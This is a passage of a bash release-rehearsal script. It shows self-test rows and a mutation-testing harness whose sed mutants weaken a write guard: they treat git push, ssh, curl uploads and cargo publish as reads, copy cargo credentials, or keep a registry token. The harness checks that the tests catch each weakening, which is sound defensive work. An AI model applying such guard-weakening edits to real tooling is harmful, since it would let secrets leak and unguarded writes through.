    mr a_broken_row_is_a_kill_named_by_it 0 'ok    m                                        killed by one rc=1' mutant_verdict m 1 $'  BROKE one rc=1\n  BROKE two'
    mr an_exit_with_no_broken_row_is_no_kill 0 'BROKE m                                        exit 2 with no broken row' mutant_verdict m 2 'mktemp failed'
    mr every_mutant_answered_and_killed_is_green 0 '--- 2/2 mutants killed, 2 answered ---' mutant_tally "$ans" a b
    mr a_mutant_with_no_answer_is_red_and_named 1 'no answer: its run ended without one' mutant_tally "$ans" a b gone
    mr a_missing_answer_is_counted 1 '--- 2/3 mutants killed, 2 answered ---' mutant_tally "$ans" a b gone
    mr no_mutant_at_all_is_red 1 '--- 0/0 mutants killed, 0 answered ---' mutant_tally "$ans"
    printf '%s\n' '  BROKE c SURVIVED' > "$ans/3" || return 2
    mr one_surviving_answer_is_red 1 '--- 2/3 mutants killed, 3 answered ---' mutant_tally "$ans" a b c
    tbad() { local pass=3 fail=1; printf '  BROKE one\n'; selftest_total; } # a table run past a broken row to its end
    tgood() { local pass=4 fail=0; selftest_total; }
    mr a_table_with_a_broken_row_ends_red 1 '--- 3/4 rows ---' tbad
    mr a_table_with_no_broken_row_ends_green 0 '--- 4/4 rows ---' tgood
    printf '  %s runner rows\n' "$((pass + fail - p0))"
}

# ------------------------------------------------------------------ mutants --
# Each mutant is "name sed-script". It must change this file, still parse, and turn --selftest RED with at
# least one BROKE row. A pattern that no longer matches is reported, never skipped. Mutants of the guard
# library are applied to a copy of it that a copy of this script sources. Each copy is laid out as the repo is, with
# the train and the workflow that wiring() reads and the autopilot.sh the cascade rows read, and the unmutated copy
# must be green there first, run as a mutant is run: a copy missing
# a file would turn every mutant RED and prove nothing.
# REHEARSE_MUTANT_JOBS mutants run at once, each in its own copy with its scratch dirs beside it. A mutant's table
# ends at its first broken row, since one is a kill. Every mutant is answered by name; one with no answer is red.
MUTANT_JOBS=${REHEARSE_MUTANT_JOBS:-4}

# first_broke_ends: from here, a row printed '  BROKE ...' by this shell ends it, rc 1. A subshell's ends nothing.
first_broke_ends() {
    first_broke_depth=$BASH_SUBSHELL
    printf() { builtin printf "$@" || return; [ "$BASH_SUBSHELL" != "$first_broke_depth" ] || [[ $1 != '  BROKE '* ]] || exit 1; }
}

# mutant_verdict NAME RC OUTPUT -> that mutant's answer line, from its case table's exit status and output
mutant_verdict() {
    local row
    case "$2:$3" in
        0:*) printf '  BROKE %-40s SURVIVED: the case table stayed green\n' "$1" ;;
        *"  BROKE "*) row=${3#*"  BROKE "}; row=${row%%$'\n'*}; printf '  ok    %-40s killed by %s\n' "$1" "${row:0:100}" ;;
        *) printf '  BROKE %-40s exit %s with no broken row: not a kill\n' "$1" "$2" ;;
    esac
}

# mutant_tally DIR NAME... : DIR/I is the answer of the Ith NAME. A name with none is red and named here. rc 0 only
# when there is a mutant and every one answered ok.
mutant_tally() {
    local d=$1 i=0 pass=0 answered=0 name
    shift
    for name in "$@"; do
        i=$((i + 1))
        if [ ! -s "$d/$i" ]; then printf '  BROKE %-40s no answer: its run ended without one\n' "$name"; continue; fi
        answered=$((answered + 1))
        case $(cat -- "$d/$i") in "  ok    "*) pass=$((pass + 1)) ;; esac
    done
    printf -- '--- %s/%s mutants killed, %s answered ---\n' "$pass" "$#" "$answered"
    [ "$#" -gt 0 ] && [ "$answered" = "$#" ] && [ "$pass" = "$#" ]
}

mutants() {
    local tmp name file expr dir o rc names=()
    [[ $MUTANT_JOBS =~ ^[1-9][0-9]?$ ]] || die3 "REHEARSE_MUTANT_JOBS must be 1 to 99, not '$MUTANT_JOBS'"
    tmp="$(mktemp -d)"
    case "$tmp" in ?*/tmp.?*) : ;; *) echo "mktemp gave '${tmp:-}', refusing"; return 2 ;; esac
    trap selftest_cleanup RETURN
    mdir() { # mdir -> DIR/scripts/release of a fresh copy of what the case table reads
        local d
        d=$(mktemp -d "${tmp:?}/m.XXXXXX") && mkdir -p "$d/scripts/release" "$d/.github/workflows" \
            && cp -- "$SCRIPT_PATH" "$SCRIPT_DIR/lib_write_guard.sh" "$SCRIPT_DIR/lib_rehearsal.sh" "$SCRIPT_DIR/lib_release_params.sh" "$SCRIPT_DIR/nightly_greens.sh" \
                "$SCRIPT_DIR/release_lanes.sh" "$SCRIPT_DIR/autopilot.sh" "$TRAIN_SCRIPT" "$d/scripts/release/" \
            && cp -- "$REHEARSAL_WF" "$d/.github/workflows/" && printf '%s/scripts/release' "$d"
    }
    mrun() { # mrun DIR: the case table of DIR's copy; a table that ends early leaves its scratch dirs, which go with $tmp
        TMPDIR="${1%/scripts/release}" REHEARSE_FIRST_BROKE=1 REHEARSE_CASCADE="$SCRIPT_DIR/../cascade-publish.sh" \
            bash "$1/rehearse.sh" --selftest < /dev/null 2>&1
    }
    mone() { # mone I NAME FILE EXPR -> that mutant's answer, on stdout and in $tmp/ans/I
        local i=$1 name=$2 file=$3 expr=$4 dir o rc=0 line
        dir=$(mdir) || return 1 # no answer: mutant_tally names it
        sed -i -e "$expr" "$dir/$file"
        if cmp -s "$dir/$file" "$SCRIPT_DIR/$file"; then
            line=$(printf '  BROKE %-40s changed nothing: its pattern no longer matches' "$name")
        elif ! bash -n "$dir/$file" 2>/dev/null; then
            line=$(printf '  BROKE %-40s does not parse: a RED from it would prove nothing' "$name")
        else
            o="$(mrun "$dir")" || rc=$?
            line=$(mutant_verdict "$name" "$rc" "$o")
        fi
        printf '%s\n' "$line" > "$tmp/ans/$i" && printf '%s\n' "$line"
        rm -rf -- "${dir%/scripts/release}" # the answer is kept; the copy and what its table left go now
    }
    mkdir "$tmp/ans" && dir=$(mdir) || return 2
    rc=0; o="$(mrun "$dir")" || rc=$?
    if [ "$rc" != 0 ]; then
        printf '  BROKE %-40s the unmutated copy is not green in the mutant dir (exit %s): %s\n' baseline "$rc" "$(printf '%s\n' "$o" | grep -m 3 '^  BROKE ' | tr '\n' '|')"
        return 1
    fi
    while read -r name file expr; do
        [ -n "$name" ] || continue
        names+=("$name")
        while [ "$(jobs -rp | wc -l)" -ge "$MUTANT_JOBS" ]; do wait -n; done
        mone "${#names[@]}" "$name" "$file" "$expr" < /dev/null &
    done <<'MUTANTS'
push_is_a_read               lib_write_guard.sh  s/push|send-email|request-pull|svn|p4) echo "WRITE git \$sub"/send-email|request-pull|svn|p4) echo "WRITE git $sub"/
tag_list_flag_ignored        lib_write_guard.sh  s/-l|--list|-v|--verify) list=1 ;;/-v|--verify) list=1 ;;/
tag_positional_is_a_read     lib_write_guard.sh  s/\*) pos=1 ;;/*) ;;/
tag_value_flags_not_skipped  lib_write_guard.sh  s/--contains|--no-contains|--points-at|--merged|--no-merged|--sort|--format|--color|--column) skip=1 ;;/--zz) skip=1 ;;/
outside_state_is_inside      lib_write_guard.sh  s/\[ "\$p" = "\$s" \] || \[ "\${p#"\$s"\/}" != "\$p" \]/true/
dash_c_ignored               lib_write_guard.sh  s/-C) dir=\$(cd/-Q) dir=$(cd/
git_dir_ignored              lib_write_guard.sh  s/--git-dir=\*) gitdir=\${a#--git-dir=}; shift ;;/--git-dir=*) shift ;;/
global_config_is_local       lib_write_guard.sh  s/case \$a in --global|--system)/case $a in --zz)/
unknown_git_is_a_read        lib_write_guard.sh  /^wg_git_read() {$/,/^}$/s/^        \*) return 1 ;;$/        *) return 0 ;;/
gh_body_is_a_get             lib_write_guard.sh  s/method=POST; else method=GET/method=GET; else method=GET/
gh_method_ignored            lib_write_guard.sh  s/-X|--method) skip=m ;;/-X|--method) skip=1 ;;/
gh_mutation_is_a_read        lib_write_guard.sh  s/echo "WRITE gh api graphql mutation"/echo READ/
gh_unknown_is_a_read         lib_write_guard.sh  s/\*) echo "WRITE gh \$cmd\${sub:+ \$sub}" ;;/*) echo READ ;;/
gh_release_create_read       lib_write_guard.sh  s/release:view|release:list|release:download/release:view|release:list|release:download|release:create/
gh_workflow_run_read         lib_write_guard.sh  s/|workflow:view|workflow:list|/|workflow:view|workflow:list|workflow:run|/
cargo_publish_read           lib_write_guard.sh  s/echo "WRITE cargo publish (no --dry-run)"/echo READ/
cargo_install_anywhere       lib_write_guard.sh  s/echo "WRITE cargo install into \$root (outside the state dir)"/echo READ/
cargo_toolchain_is_sub       lib_write_guard.sh  s/+\*|-q|--quiet/-q|--quiet/
curl_body_is_a_read          lib_write_guard.sh  s/\[ -n "\$why" \] || why="WRITE curl \${a%%=\*} (a body or an upload)"/:/
curl_unknown_is_a_read       lib_write_guard.sh  s/unsafe=1; \[ -n "\$why" \] || why="WRITE curl \$a (unknown option)"/:/
ssh_is_a_read                lib_write_guard.sh  s/ssh|scp|sftp) v="WRITE/ssh|scp|sftp) v="READ/
stub_runs_a_write            lib_write_guard.sh  s/^        READ) exec "\$real" "\$@" ;;$/        *) exec "$real" "$@" ;;/
stub_records_nothing         lib_write_guard.sh  s/>> "\${WG_CALLS:?}"/> \/dev\/null/
credentials_copied           rehearse.sh         s/for f in registry git config.toml config; do/for f in registry git config.toml config credentials.toml; do/
credentials_legacy_copied    rehearse.sh         s/for f in registry git config.toml config; do/for f in registry git config.toml config credentials; do/
token_kept                   rehearse.sh         s/printf 'unset CARGO_REGISTRY_TOKEN\\n'/printf 'export CARGO_REGISTRY_TOKEN=set\\n'/
cargo_home_bin_not_guarded   rehearse.sh         s/rm -f "\${bin:?}\/\${t:?}"/[ -e "${bin:?}\/${t:?}" ] \&\& continue/
writes_not_counted           rehearse.sh         s/\$3 == "WRITE" || \$3 == "MISSING"/$3 == "MISSING"/
missing_not_counted          rehearse.sh         s/\$3 == "WRITE" || \$3 == "MISSING"/$3 == "WRITE"/
unreached_is_green           rehearse.sh         s/unreached) printf 'RED   stage %-13s unreached/unreached) continue; printf 'RED   stage %-13s unreached/
other_commit_is_green        rehearse.sh         s/if \[ "\$commit" = "\$c" \] ||/if true ||/
bump_parent_not_checked      rehearse.sh         s/\&\& \[ "\$bparent" = "\$c" \]; }/; }/
dledger_sig_ignored          rehearse.sh         s/\[ -n "\$hit" \] \&\& { echo "OPEN in \$s: \$hit"; return; }/:/
unreached_d_row_clears       rehearse.sh         s/\[ "\$rc" = 0 \] || notrun="\$notrun \$s(\${rc:-not run})"/:/
d7_claude_allowed            rehearse.sh         s/^FORBIDDEN_BUMP_TRAILER_RE=.*/FORBIDDEN_BUMP_TRAILER_RE='^NEVER_MATCH_FORBIDDEN_TRAILER\$'/
d7_no_trailer_clears         rehearse.sh         s/echo "OPEN in the bump commit: no valid Author-Cop trailer"/echo CLEAR/
green_with_reds              rehearse.sh         s/if \[ "\$reds" -eq 0 \]; then echo "VERDICT GREEN/if true; then echo "VERDICT GREEN/
lane_unset_env_reads         lib_rehearsal.sh    s/\[ -n "\$train" \] \&\& \[ -n "\$c" \] ||/true ||/
lane_bundle_count_ignored    lib_rehearsal.sh    s/\[ "\$n" = 1 \] ||/true ||/
lane_bundle_c_ignored        lib_rehearsal.sh    s/\[ "\$bc" = "\$c" \] ||/true ||/
lane_red_is_green            lib_rehearsal.sh    s/\[ "\$state" = green \] ||/true ||/
lane_other_head_green        lib_rehearsal.sh    s/\[ "\$head" = "\$c" \] ||/true ||/
lane_no_run_id_green         lib_rehearsal.sh    s/\[\[ \$run =~ \^\[0-9\]+\$ \]\] ||/true ||/
stage_status_whole_file      rehearse.sh         s/tail -c +"\$((s0 + 1))" -- "\$st\/ap\/STATUS"/cat -- "$st\/ap\/STATUS"/
stage_status_not_captured    rehearse.sh         s/\[ -f "\$st\/ap\/STATUS" \] \&\& {/false \&\& {/
stage_gate_files_dropped     rehearse.sh         s/done < <(ap_gate_files "\$st\/ap" | /done < <(true | /
stage_old_files_kept         rehearse.sh         s/LC_ALL=C comm -13 <(printf '%s\\n' "\$before") - | cut -f1)/cut -f1)/
stage_content_ignored        rehearse.sh         s/"\$(sha256sum < "\$1\/\$f")"/-/
handoff_any_parent           rehearse.sh         s/\[ "\$(git -C "\$st\/ap\/bump" rev-parse --verify -q "\$h^")" = "\$c" \] || return 1/:/
handoff_main_not_moved       rehearse.sh         s/git -C "\$st\/origin.git" fetch -q "\$st\/clone" "+refs\/rehearsal\/bump:refs\/heads\/main" || return 1/:/
lib_rehearsal_sets_errexit   lib_rehearsal.sh    s/^rehearsal_lane() {$/set -e\nrehearsal_lane() {/
lib_guard_sets_option        lib_write_guard.sh  s/^wg_inside() {$/set +H\nwg_inside() {/
handoff_mc_not_exported      rehearse.sh         s/printf 'export RELEASE_REHEARSAL_MC=%q\\n' "\$h" >> "\$env"/:/
ids_reset_skipped            rehearse.sh         s/\$5 = "failure"/$5 = $5/
ids_tree_not_release_scripts rehearse.sh         s/^IDS_TREE=scripts\/release$/IDS_TREE=contracts/
ids_policy_is_the_stop_list  rehearse.sh         s/^IDS_POLICY=contracts\/model-capability-ladder-v1.yaml$/IDS_POLICY=contracts\/release-ready-v1.yaml/
ids_type_unchecked           rehearse.sh         s/ \&\& \[ "\$(git -C "\$g" cat-file -t "\$id")" = "\$want" \]//
ids_reset_names_nothing      rehearse.sh         s/\[ "\${a\[i\]}" = "\${b\[i\]}" \] ||/true ||/
missing_c_is_a_reset         rehearse.sh         s/^                1) why=\$ids ;;/                1|2) why=$ids ;;/
day_runs_get_ids             rehearse.sh         s/NR > 1 \&\& \$3 == "main" \&\& (\$4 == "schedule" || \$4 == "workflow_dispatch") \&\& substr(\$2, 1, 10) <= asof {/NR > 1 \&\& substr($2, 1, 10) <= asof {/
dispatch_skipped_by_walk     rehearse.sh         s/NR > 1 \&\& \$3 == "main" \&\& (\$4 == "schedule" || \$4 == "workflow_dispatch")/NR > 1 \&\& \$3 == "main" \&\& (\$4 == "schedule")/
dispatch_reset_not_judged    rehearse.sh         s/        \$3 == "main" \&\& (\$4 == "schedule" || \$4 == "workflow_dispatch") \&\& (\$1 in reset)/        \$3 == "main" \&\& \$4 == "schedule" \&\& (\$1 in reset)/
c_keyed_on_head              rehearse.sh         s/ids=\$(release_ids "\$repo" "\$c" 2>\&1)/ids=$(release_ids "$repo" "$hd" 2>\&1)/
record_without_c_counts      rehearse.sh         s/\[\[ \$e =~ \^\[0-9a-f\]{40}\$ \]\] ||/true ||/
sources_not_compared         rehearse.sh         s/\[ "\$t" = "\$e" \] ||/true ||/
missing_record_is_a_reset    rehearse.sh         s/o=\$(night_record "\$cache" "\$id" "\$at" 2>\&1) ||/o=$(night_record "$cache" "$id" "$at" 2>\&1) || true ||/
records_not_kept             rehearse.sh         s/if \[ ! -d "\$cache\/rec\/\$id.\$at" \]; then/if true; then/
record_repo_dropped          rehearse.sh         s/gh run download "\$2" -R "\$REPO" -n/gh run download "$2" -n/
artifact_name_changed        rehearse.sh         s/^RECORD_ARTIFACT=release-rehearsal$/RECORD_ARTIFACT=release-rehearsal-night/
record_layout_changed        rehearse.sh         s/"\$1\/rehearsal\/night.env" 2>\/dev\/null/"$1\/night.env" 2>\/dev\/null/
record_floor_skipped         rehearse.sh         s/rate_first() { \[ "\$rated" = 1 \] ||/rate_first() { true ||/
other_lanes_reset            rehearse.sh         s/if \[ "\$lane" = other \]; then/if false; then/
other_lanes_judged           rehearse.sh         s/^        \$1 in other { next }$//
lane_of_a_cut_list           rehearse.sh         s/elif .total_count > (.jobs | length) then "cut"/elif false then "cut"/
lane_unread_is_unknown       rehearse.sh         s/|| { echo "the jobs of run \$2 cannot be read" >\&2; return 2; }/|| { echo unknown; return 0; }/
no_pick_is_another_lane      rehearse.sh         s/if length == 0 then "unknown"/if length == 0 then "other"/
any_pick_is_another_lane     rehearse.sh         s/ and .conclusion == "skipped") then "other"/) then "other"/
missed_night_passed_over     rehearse.sh         s/if missed_day; then return 2; fi/:/
missed_night_last_day_only   rehearse.sh         s/^            if missed_day; then return 2; fi$/            :/
missed_night_not_last_day    rehearse.sh         s/^    if missed_day; then return 2; fi$/    :/
no_run_yet_not_named         rehearse.sh         s/printf 'MISSED night/true 'MISSED night/
never_started_read_for_jobs  rehearse.sh         s/if \[ "\$co" != startup_failure \]; then/if true; then/
lane_job_is_the_lanes_pick   rehearse.sh        s/^LANE_JOB=pick$/LANE_JOB="pick C"/
record_floor_off_the_pass_start rehearse.sh         s/o=\$(rate_ok "\$relpath" 2>\&1)/o=$(rate_ok 0 2>\&1)/
walk_past_the_need           rehearse.sh         s/\[ "\$n" -ge "\$STREAK_NEED" \]/[ "$n" -gt "$STREAK_NEED" ]/
need_raised_to_three         rehearse.sh         s/^STREAK_NEED=1$/STREAK_NEED=3/
need_raised_to_two           rehearse.sh         s/^STREAK_NEED=1$/STREAK_NEED=2/
receipts_count_three         rehearse.sh         s/END { exit (n != need) }/END { exit (n != 3) }/
walk_past_a_red              rehearse.sh         s/if \[ "\$red" = 1 \] || \[ "\$n"/if false || [ "$n"/
reset_not_red                rehearse.sh         s/>> "\$cache\/resets.tsv"; red=1/>> "$cache\/resets.tsv"; red=0/
failure_does_not_end_walk    rehearse.sh         s/success:\*|failure:\*|timed_out/success:*|timed_out/
retried_does_not_end_walk    rehearse.sh         s/success:\*|failure:\*/failure:*/
pending_night_read           rehearse.sh         s/^            success:1) ;;/            success:1|-:1) ;;/
cut_not_applied              rehearse.sh         s/cut != "" \&\& substr(\$2, 1, 10) <= cut { next }/cut != "" \&\& 0 { next }/
receipt_names_head_as_c      rehearse.sh         s/substr(\$2, 1, 10), c\[\$1\], \$7, ids/substr($2, 1, 10), $7, $7, ids/
six_column_history_read      rehearse.sh         s/\[ "\$hdr" = "\$(printf 'run_id/[ -n "$hdr" ] || [ "$hdr" = "$(printf 'run_id/
receipts_not_printed         rehearse.sh         s/printf "RECEIPT run %s night/printf "RCPT run %s night/
runs_of_another_workflow     rehearse.sh         s/actions\/workflows\/\$WORKFLOW\/runs/actions\/workflows\/release-rehearsal-nightly.yml\/runs/
etag_not_sent                rehearse.sh        s/\[ -s "\$cache\/runs.etag" \] \&\& \[ -s "\$cache\/runs.json" \] \&\& hdr=/false \&\& hdr=/
rate_floor_ignored           rehearse.sh         s/\[ "\$rem" -ge "\$fl" \] || { echo "core remaining/true || { echo "core remaining/
night_ids_dropped            rehearse.sh         s/then printf 'IDS=%s\\n' "\$ids"/then :/
judge_ids_unchecked          rehearse.sh         s/if \[\[ \$ids =~ \^tree=/if true || [[ $ids =~ ^tree=/
release_path_keeps_floor     rehearse.sh         s/if \[ "\$relpath" = 1 \]; then fl=0; fi/:/
nights_lose_the_floor        rehearse.sh         s/relpath=\${3:-0}/relpath=1/
pick_not_measured_line_counts rehearse.sh         s/\[ "\$state" != not_measured \] || continue/true || continue/
pick_bundle_unchecked        rehearse.sh         s/\[ "\$v" = "\$state" \] || {/true || {/
pick_not_first_parent        rehearse.sh         s/rev-list --first-parent -n "\$PICK_DEPTH"/rev-list -n "$PICK_DEPTH"/
pick_unbounded               rehearse.sh         s/ -n "\$PICK_DEPTH" refs\/rehearsal\/main/ refs\/rehearsal\/main/
pick_depth_two_days          rehearse.sh         s/^PICK_DEPTH=200$/PICK_DEPTH=60/
age_off_by_one               rehearse.sh         s/"\$((k - 1))" "\${mh:0:10}"/"$k" "${mh:0:10}"/
age_any_parent               rehearse.sh         s/rev-list --first-parent "\$mh"/rev-list "$mh"/
age_not_judged               rehearse.sh         s/AGE   C is %s at the night/AGE   %s/
pick_models_red_refused      rehearse.sh         s/ (green|red|not_measured)\$'/ (green|not_measured)$'/
pick_cpu_red_refused         rehearse.sh         s/\\t(green|red)\\t/\\t(green)\\t/
pick_models_side_unchecked   rehearse.sh         s/if \[ -n "\${models\[\$sha\]:-}" \] && /if /
pick_cpu_side_unchecked      rehearse.sh         s/ && \[ -n "\${cpu\[\$sha\]:-}" \]; then/; then/
pick_stale_evidence_read     rehearse.sh         s/refs\/rehearsal\/\$EVIDENCE_BRANCH" || {/refs\/rehearsal\/$EVIDENCE_BRANCH" || true || {/
pick_main_fetch_ignored      rehearse.sh         s/"+refs\/heads\/main:refs\/rehearsal\/main" || {/"+refs\/heads\/main:refs\/rehearsal\/main" || true || {/
pick_index_state_unchecked   rehearse.sh         s/ (green|red|not_measured)\$'/ ([a-z_]+)$'/
pick_duplicates_allowed      rehearse.sh         s/\[ -z "\${seen\[\$sha\]:-}" \] || {/true || {/
pick_cpu_rc_ignored          rehearse.sh         s/rows=\$(cpu_measured "\$cache\/cpu") || {/rows=$(cpu_measured "$cache\/cpu") || true || {/
pick_cpu_rows_unvalidated    rehearse.sh         s/\[\[ \$line =~ \$cre \]\] || {/true || {/
pick_shallow_allowed         rehearse.sh         s/--is-shallow-repository 2>\/dev\/null)" = false \] || {/--is-shallow-repository 2>\/dev\/null)" = false ] || true || {/
pick_cpu_reader_not_called   rehearse.sh         s/^cpu_measured() { bash .*; }$/cpu_measured() { :; }/
pick_c_not_printed           rehearse.sh         s/printf '%s\\n' "\$sha"; return 0/return 0/
pick_cache_optional          rehearse.sh         s/^    \[ -n "\$cache" \] || die3 "--pick-c needs --cache DIR"$/    :/
pick_index_last_line_dropped rehearse.sh         s/while IFS= read -r line || \[ -n "\$line" \]; do/while IFS= read -r line; do/
pick_no_index_read_as_empty  rehearse.sh         s/\/INDEX" > "\$f" 2>\/dev\/null || {/\/INDEX" > "$f" 2>\/dev\/null || true || {/
pick_wrong_models_dir        rehearse.sh         s/^MODELS_DIR=models-crux$/MODELS_DIR=models/
pick_wrong_evidence_branch   rehearse.sh         s/^EVIDENCE_BRANCH=nightly-evidence$/EVIDENCE_BRANCH=evidence/
pick_receipt_depth_wrong     rehearse.sh         s/"\$sha" "\$k" "\${models\[\$sha\]}"/"$sha" 0 "${models[$sha]}"/
lanes_stage_no_commit        rehearse.sh         s/ --commit "\$RELEASE_REHEARSAL_C" \${RELEASE/ ${RELEASE/
t2_stage_no_commit           rehearse.sh         s/t2_preflight.sh "\$V" --commit "\$RELEASE_REHEARSAL_C"$/t2_preflight.sh "$V"/
t2_stage_bare                rehearse.sh         s/^t2|-|stage_t2$/t2|-|bash scripts\/release\/t2_preflight.sh "$V" --commit "$RELEASE_REHEARSAL_C"/
t2_crux_dir_unexported       rehearse.sh         s/export MODEL_LADDER_CRUX_DIR="$d" CRUX_CERT=/export CRUX_CERT=/
lanes_stage_in_run_dropped   rehearse.sh         s/ \${RELEASE_REHEARSAL_IN_RUN:+--in-run "\$RELEASE_REHEARSAL_IN_RUN"}//
lanes_stage_in_run_always    rehearse.sh         s/\${RELEASE_REHEARSAL_IN_RUN:+--in-run "\$RELEASE_REHEARSAL_IN_RUN"}/--in-run "$RELEASE_REHEARSAL_IN_RUN"/
guard_env_drops_in_run       rehearse.sh         s/ RELEASE_REHEARSAL_IN_RUN=%q\\n' "\$c" "\$st\/train" "\$run"/\\n' "$c" "$st\/train"/
run_night_drops_in_run       rehearse.sh         s/install_guard "\$st" "\$commit" "\$inrun"/install_guard "$st" "$commit"/
in_run_unvalidated           rehearse.sh         s/^    \[ -z "\$inrun" \] || \[\[ \$inrun =~ .*must be a run id.*$/    :/
wiring_missing_wf_unnamed    rehearse.sh         s/\[ -f "\$wf" \] || { printf '%s is missing' "\$wf"; return 1; }/:/
wiring_missing_train_unnamed rehearse.sh         s/\[ -f "\$tr" \] || { printf '%s is missing' "\$tr"; return 1; }/:/
wiring_train_names_unchecked rehearse.sh         s/|| { printf 'miswired: the train names no INRUN_CALLER/|| true || { printf 'x/
wiring_train_from_unchecked  rehearse.sh         s/\[ "\$from" = ".github\/workflows\/\$WORKFLOW" \] || bad=/true || bad=/
wiring_capture_count_free    rehearse.sh         s/\[ "\${#caps\[@\]}" -eq 3 \] || {/true || {/
wiring_captures_not_deduped  rehearse.sh         s/ | awk '!s\[\$0\]++')$/)/
wiring_names_keep_comments   rehearse.sh         s/ sub(\/\[ \\t\]+#\.\*\$\/, "", v);//
wiring_step_runs_past_its_end rehearse.sh        s/{ if (hit) exit; s = "" }/{ s = "" }/
wiring_one_takes_two_jobs    rehearse.sh         s/wr_one() { .*/wr_one() { [ -n "$1" ]; }/
wiring_own_lane_names_free   rehearse.sh         s/\[ -z "\$found" \] || bad="\$bad \$caller(prefix/true || bad="$bad $caller(prefix/
wiring_caller_hard_coded     rehearse.sh         s/caller=\$(wr_tv INRUN_CALLER)/caller=lanes/
wiring_caller_uses_free      rehearse.sh         s/|| bad="\$bad train(INRUN_WF=\$wfl)"/|| :/
wiring_caller_ref_free       rehearse.sh         s/|| bad="\$bad \$caller(ref-C)"/|| :/
wiring_caller_input_free     rehearse.sh         s/|| bad="\$bad \$caller(caller)"/|| :/
wiring_caller_name_unnamed   rehearse.sh         s/|| { bad="\$bad \$lane(name)"; continue; }/|| continue/
wiring_lane_list_unchecked   rehearse.sh         s/ && \[ -n "\$inl" \]; } ||/; } ||/
wiring_first_lane_only       rehearse.sh         s/for lane in \${inl\/\/|\/ }; do/for lane in ${inl%%|*}; do/
wiring_pick_run_unnamed      rehearse.sh         s/wr_one "\$pk" || bad="\$bad pick(run)"/:/
wiring_lanes_pick_unnamed    rehearse.sh         s/    else bad="\$bad \$caller(pick)"; fi/    fi/
wiring_lanes_pick_needs_free rehearse.sh         s/|| bad="\$bad \$caller(pick-needs)"/|| :/
wiring_lane_needs_free       rehearse.sh         s/{ grep -qxF "\${pl:-none}" <<< "\$found" && /{ /
wiring_lane_measure_free     rehearse.sh         s/ && grep -qxF "measure-\$lk" <<< "\$found"; }/; }/
wiring_lane_checkout_free    rehearse.sh         s/|| bad="\$bad \$lane(checkout-at-C)"/|| :/
wiring_lane_assert_free      rehearse.sh         s/|| bad="\$bad \$lane(assert)"/|| :/
wiring_lane_assert_c_free    rehearse.sh         s/|| bad="\$bad \$lane(assert-C)"/|| :/
wiring_lane_verdict_free     rehearse.sh         s/|| bad="\$bad \$lane(verdict)"/|| :/
wiring_lane_green_only_free  rehearse.sh         s/|| bad="\$bad \$lane(green-only)"/|| :/
wiring_lane_may_fail         rehearse.sh         s/|| bad="\$bad \$lane(continue-on-error)"/|| :/
wiring_models_by_name_alone  rehearse.sh         s/if grep -qF -e "      - name: \${caps\[1\]}\$at" .*<<< "\$b"; then mk=/if true; then mk=/
wiring_models_by_assert_only rehearse.sh         s/ -e "      - name: \${caps\[2\]}" <<< "\$b"; then mk=/ <<< "$b"; then mk=/
wiring_models_needs_free     rehearse.sh         s/|| bad="\$bad \$models(needs)"/|| :/
wiring_needs_pick_free       rehearse.sh         s/for k in "\$pk" "\${lks/for k in "${lks/
wiring_needs_lanes_free      rehearse.sh         s/for k in "\$pk" "\${lks\[@\]}" /for k in "$pk" /
wiring_crux_bundle_free      rehearse.sh         s/|| bad="\$bad \$rk(crux-bundle)"/|| :/
wiring_crux_take_free        rehearse.sh         s/|| bad="\$bad \$rk(crux-take)"/|| :/
wiring_crux_dir_free         rehearse.sh         s/|| bad="\$bad \$rk(crux-dir)"/|| :/
wiring_models_c_free         rehearse.sh         s/|| bad="\$bad \$models(C)"/|| :/
wiring_models_checkout_free  rehearse.sh         s/|| bad="\$bad \$models(checkout-at-C)"/|| :/
wiring_models_assert_free    rehearse.sh         s/|| bad="\$bad \$models(assert)"/|| :/
wiring_assert_read_as_relay  rehearse.sh         s/"      - name: \${caps\[1\]}\$at"/"      - name: ${caps[2]}$at"/
wiring_models_relay_free     rehearse.sh         s/|| bad="\$bad \$models(relay)"/|| :/
wiring_relay_may_fail        rehearse.sh         s/|| bad="\$bad \$models(continue-on-error)"/|| :/
wiring_relayed_unnamed       rehearse.sh         s/if \[ -z "\$found" \]; then bad="\$bad \$models(relayed)"/if false; then :/
wiring_relayed_if_free       rehearse.sh         s/|| bad="\$bad \$models(relayed-if)"/|| :/
wiring_relayed_state_free    rehearse.sh         s/|| bad="\$bad \$models(relayed-state)"/|| :/
wiring_green_only_free       rehearse.sh         s/|| bad="\$bad \$models(green-only)"/|| :/
wiring_models_name_unnamed   rehearse.sh         s/    else bad="\$bad \$models(name)"; fi/    fi/
wiring_needs_models_free     rehearse.sh         s/ "\${lks\[@\]}" "\$mk"; do/ "${lks[@]}"; do/
wiring_night_c_free          rehearse.sh         s/|| bad="\$bad \$rk(C)"/|| :/
wiring_night_in_run_free     rehearse.sh         s/|| bad="\$bad \$rk(in-run)"/|| :/
wiring_night_run_unnamed     rehearse.sh         s/    else bad="\$bad night(run)"; fi/    fi/
wiring_gate_run_unnamed      rehearse.sh         s/    else bad="\$bad gate(run)"; fi/    fi/
wiring_gate_night_commit_free rehearse.sh        s/if \[ -z "\$found" \]; then bad="\$bad gate(night-commit)"/if false; then :/
wiring_gate_night_commit_if_free rehearse.sh     s/|| bad="\$bad gate(night-commit-if)"/|| :/
wiring_night_c_run_unnamed   rehearse.sh         s/    else bad="\$bad night-c(run)"; fi/    fi/
wiring_night_c_night_commit_free rehearse.sh     s/|| bad="\$bad night-c(night-commit)"/|| :/
cascade_bare_under_policy    rehearse.sh         s/1) MODEL_LADDER_CRUX_DIR=[^ ]* CRUX_CERT=[^ ]* /1) /
cascade_cert_not_this_v      rehearse.sh         s/CRUX_CERT="\$w\/evidence\/crux\/\$V\//CRUX_CERT="$w\/evidence\/crux\//
cascade_crux_dir_elsewhere   rehearse.sh         s/MODEL_LADDER_CRUX_DIR="\$RELEASE_AP\/models-t1"/MODEL_LADDER_CRUX_DIR="$RELEASE_AP\/models"/
cascade_runs_in_the_clone    rehearse.sh         s/^    cd -- "\$w" || return 1$/    :/
cascade_worktree_unchecked   rehearse.sh         s/if \[ -z "\$h" \] || \[ "\$h" != "\${RELEASE_REHEARSAL_MC:-}" \]; then/if false; then/
cascade_odd_policy_bare      rehearse.sh         s/^        0) bash scripts\/cascade-publish.sh --rehearse ;;$/        *) bash scripts\/cascade-publish.sh --rehearse ;;/
cascade_policy_not_about_v   rehearse.sh         s/ap_policy_applies "\$V" ) \\$/ap_policy_applies ) \\/
